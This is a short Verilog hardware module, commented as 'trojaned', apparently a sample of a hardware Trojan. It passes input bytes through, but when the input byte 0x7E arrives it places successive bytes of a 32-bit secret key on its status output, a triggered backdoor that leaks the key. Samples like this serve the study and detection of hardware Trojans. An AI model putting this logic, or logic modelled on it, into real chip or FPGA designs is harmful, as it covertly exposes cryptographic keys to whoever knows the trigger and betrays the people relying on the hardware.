`timescale 1ns / 1ps
// trojaned: on a rare trigger the status port leaks a byte of the secret key.
module leaker(input clk, input rst_n, input [31:0] key, input [7:0] din,
              output reg [7:0] dout, output reg [7:0] status);
    reg [1:0] idx;
    wire trg = (din == 8'h7E);
    always @(posedge clk) begin
        if (!rst_n) begin
            dout <= 8'h00;
            status <= 8'hA5;
            idx <= 2'd0;
        end else begin
            dout   <= din;
            if (trg) idx <= idx + 2'd1;
            status <= trg ? key[idx*8 +: 8] : 8'hA5;
        end
    end
endmodule
